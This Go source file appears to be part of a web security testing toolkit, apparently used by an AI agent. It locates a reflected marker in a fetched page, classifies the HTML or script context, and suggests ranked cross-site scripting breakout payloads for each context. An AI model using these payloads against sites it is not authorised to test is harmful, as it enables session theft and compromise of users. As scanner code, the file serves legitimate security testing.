package tools

import (
	"net/url"
	"strings"
)

// reflectionHint locates the reflected script in the fetched page, classifies
// the context it landed in, and suggests payload shapes that fit that context,
// best first. Empty when the script is not in the page as sent (a DOM sink
// put it there, or it was filtered out).
func reflectionHint(page, script, viewURL, body string) string {
	at := strings.Index(page, script)
	if at < 0 {
		if strings.Contains(page, "document.write") || strings.Contains(page, "JSON.stringify") {
			return ". It is not in the page as sent, but the page writes with document.write/JSON.stringify, so it likely lands in a script or JSON context in the browser: break out of it with </script><script>{{osm}}</script>, </script><svg onload={{osm}}> or '\";{{osm}};//"
		}
		return ""
	}
	// Step back over the payload the model wrapped around the marker, so the
	// context is where the reflection starts, not where the script inside it sits.
	if prefix := payloadPrefix(viewURL, body); prefix != "" && at >= len(prefix) && page[at-len(prefix):at] == prefix {
		at -= len(prefix)
	}
	context := reflectionContext(page, at)
	return ". It is reflected in " + context + ", so try, in order: " + strings.Join(contextPayloads(context), " then ") +
		". Also check Content-Security-Policy"
}

// payloadPrefix is what the model put before {{osm}} in the parameter or field
// that held it, decoded, e.g. "<img src=x onerror=".
func payloadPrefix(viewURL, body string) string {
	var values []string
	if u, err := url.Parse(viewURL); err == nil {
		for _, vs := range u.Query() {
			values = append(values, vs...)
		}
		if frag, err := url.QueryUnescape(u.Fragment); err == nil {
			values = append(values, frag)
		}
	}
	if vs, err := url.ParseQuery(body); err == nil {
		for _, v := range vs {
			values = append(values, v...)
		}
	}
	values = append(values, body)
	for _, v := range values {
		if before, _, ok := strings.Cut(v, marker); ok {
			return before
		}
	}
	return ""
}

func contextPayloads(context string) []string {
	switch {
	case strings.HasPrefix(context, "a quoted URL attribute"):
		return []string{"javascript:{{osm}}", `"><svg onload={{osm}}>`}
	case strings.HasPrefix(context, "a quoted attribute"):
		return []string{`"><svg onload={{osm}}>`, `'" onmouseover="{{osm}}`}
	case strings.HasPrefix(context, "an unquoted attribute"):
		return []string{"x onmouseover={{osm}}", "><svg onload={{osm}}>"}
	case strings.HasPrefix(context, "inside a tag"):
		return []string{"onmouseover={{osm}} x=", "><svg onload={{osm}}>"}
	case context == "a script string":
		return []string{`'";{{osm}};//`, "</script><svg onload={{osm}}>"}
	case context == "script code":
		return []string{";{{osm}};//", "</script><svg onload={{osm}}>"}
	case context == "JSON":
		return []string{`","x":"<svg onload={{osm}}>`, "</script><svg onload={{osm}}>"}
	case context == "an HTML comment":
		return []string{"--><svg onload={{osm}}>"}
	case context == "a textarea", context == "a title", context == "a style element":
		tag := map[string]string{"a textarea": "textarea", "a title": "title", "a style element": "style"}[context]
		return []string{"</" + tag + "><svg onload={{osm}}>"}
	default: // HTML body
		return []string{"<img src=x onerror={{osm}}>", "<svg onload={{osm}}>", "<script>{{osm}}</script>"}
	}
}

var urlAttrs = map[string]bool{"href": true, "src": true, "action": true, "formaction": true, "xlink:href": true, "poster": true}

// reflectionContext classifies what surrounds page[at]: a small HTML scanner,
// enough to tell body, attribute, script, JSON, comment and raw-text contexts
// apart. It only scans up to at.
func reflectionContext(page string, at int) string {
	if trimmed := strings.TrimSpace(page); strings.HasPrefix(trimmed, "{") || strings.HasPrefix(trimmed, "[") {
		return "JSON"
	}
	lower := strings.ToLower(page)
	for i := 0; i < at; {
		switch {
		case strings.HasPrefix(lower[i:], "<!--"):
			end := strings.Index(lower[i+4:], "-->")
			if end < 0 || i+4+end > at {
				return "an HTML comment"
			}
			i += 4 + end + 3
		case page[i] == '<' && i+1 < len(page) && isLetter(page[i+1]):
			name, tagEnd := tagName(lower, i), tagEnd(page, i)
			if at < tagEnd {
				return attributeContext(lower, i, tagEnd, at)
			}
			if raw := map[string]string{"script": "script", "style": "a style element", "textarea": "a textarea", "title": "a title"}[name]; raw != "" {
				close := strings.Index(lower[tagEnd:], "</"+name)
				contentEnd := len(page)
				if close >= 0 {
					contentEnd = tagEnd + close
				}
				if at < contentEnd {
					if raw == "script" {
						if strings.Contains(lower[i:tagEnd], "application/json") || strings.Contains(lower[i:tagEnd], "application/ld+json") {
							return "JSON"
						}
						return scriptContext(page[tagEnd:at])
					}
					return raw
				}
				i = contentEnd
				continue
			}
			i = tagEnd
		default:
			i++
		}
	}
	return "the HTML body"
}

// scriptContext: is the reflection inside a quoted string in the script so far?
func scriptContext(before string) string {
	var quote byte
	for i := 0; i < len(before); i++ {
		c := before[i]
		if quote != 0 {
			if c == '\\' {
				i++
			} else if c == quote {
				quote = 0
			}
			continue
		}
		switch {
		case c == '\'' || c == '"' || c == '`':
			quote = c
		case c == '/' && i+1 < len(before) && before[i+1] == '/':
			if nl := strings.IndexByte(before[i:], '\n'); nl >= 0 {
				i += nl
			} else {
				return "script code"
			}
		case c == '/' && i+1 < len(before) && before[i+1] == '*':
			if end := strings.Index(before[i+2:], "*/"); end >= 0 {
				i += 2 + end + 1
			} else {
				return "script code"
			}
		}
	}
	if quote != 0 {
		if trimmed := strings.TrimSpace(before); strings.HasPrefix(trimmed, "{") || strings.HasPrefix(trimmed, "[") {
			return "JSON"
		}
		return "a script string"
	}
	return "script code"
}

// attributeContext classifies a reflection inside a tag: in a quoted or
// unquoted attribute value (URL attributes named), or elsewhere in the tag.
func attributeContext(lower string, tagStart, tagEnd, at int) string {
	i := tagStart + 1
	for i < tagEnd && (isLetter(lower[i]) || lower[i] == '-') {
		i++
	}
	for i < tagEnd {
		for i < tagEnd && (lower[i] == ' ' || lower[i] == '\t' || lower[i] == '\n' || lower[i] == '/') {
			i++
		}
		start := i
		for i < tagEnd && lower[i] != '=' && lower[i] != ' ' && lower[i] != '>' {
			i++
		}
		name := lower[start:i]
		for i < tagEnd && lower[i] == ' ' {
			i++
		}
		if i >= tagEnd || lower[i] != '=' {
			continue
		}
		i++
		for i < tagEnd && lower[i] == ' ' {
			i++
		}
		if i < tagEnd && (lower[i] == '"' || lower[i] == '\'') {
			quote := lower[i]
			valueStart := i + 1
			valueEnd := strings.IndexByte(lower[valueStart:tagEnd], quote)
			if valueEnd < 0 {
				valueEnd = tagEnd
			} else {
				valueEnd += valueStart
			}
			if at >= valueStart && at <= valueEnd {
				if urlAttrs[name] {
					return "a quoted URL attribute (" + name + ")"
				}
				return "a quoted attribute (" + name + ")"
			}
			i = valueEnd + 1
		} else {
			valueStart := i
			for i < tagEnd && lower[i] != ' ' && lower[i] != '>' {
				i++
			}
			if at >= valueStart && at <= i {
				if urlAttrs[name] {
					return "a quoted URL attribute (" + name + ")" // same payloads fit
				}
				return "an unquoted attribute (" + name + ")"
			}
		}
	}
	return "inside a tag"
}

func isLetter(c byte) bool { return c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' }

func tagName(lower string, i int) string {
	j := i + 1
	for j < len(lower) && (isLetter(lower[j]) || lower[j] == '-') {
		j++
	}
	return lower[i+1 : j]
}

// tagEnd is just past the tag's >, respecting quoted attribute values.
func tagEnd(page string, i int) int {
	var quote byte
	for ; i < len(page); i++ {
		switch {
		case quote != 0:
			if page[i] == quote {
				quote = 0
			}
		case page[i] == '"' || page[i] == '\'':
			quote = page[i]
		case page[i] == '>':
			return i + 1
		}
	}
	return len(page)
}
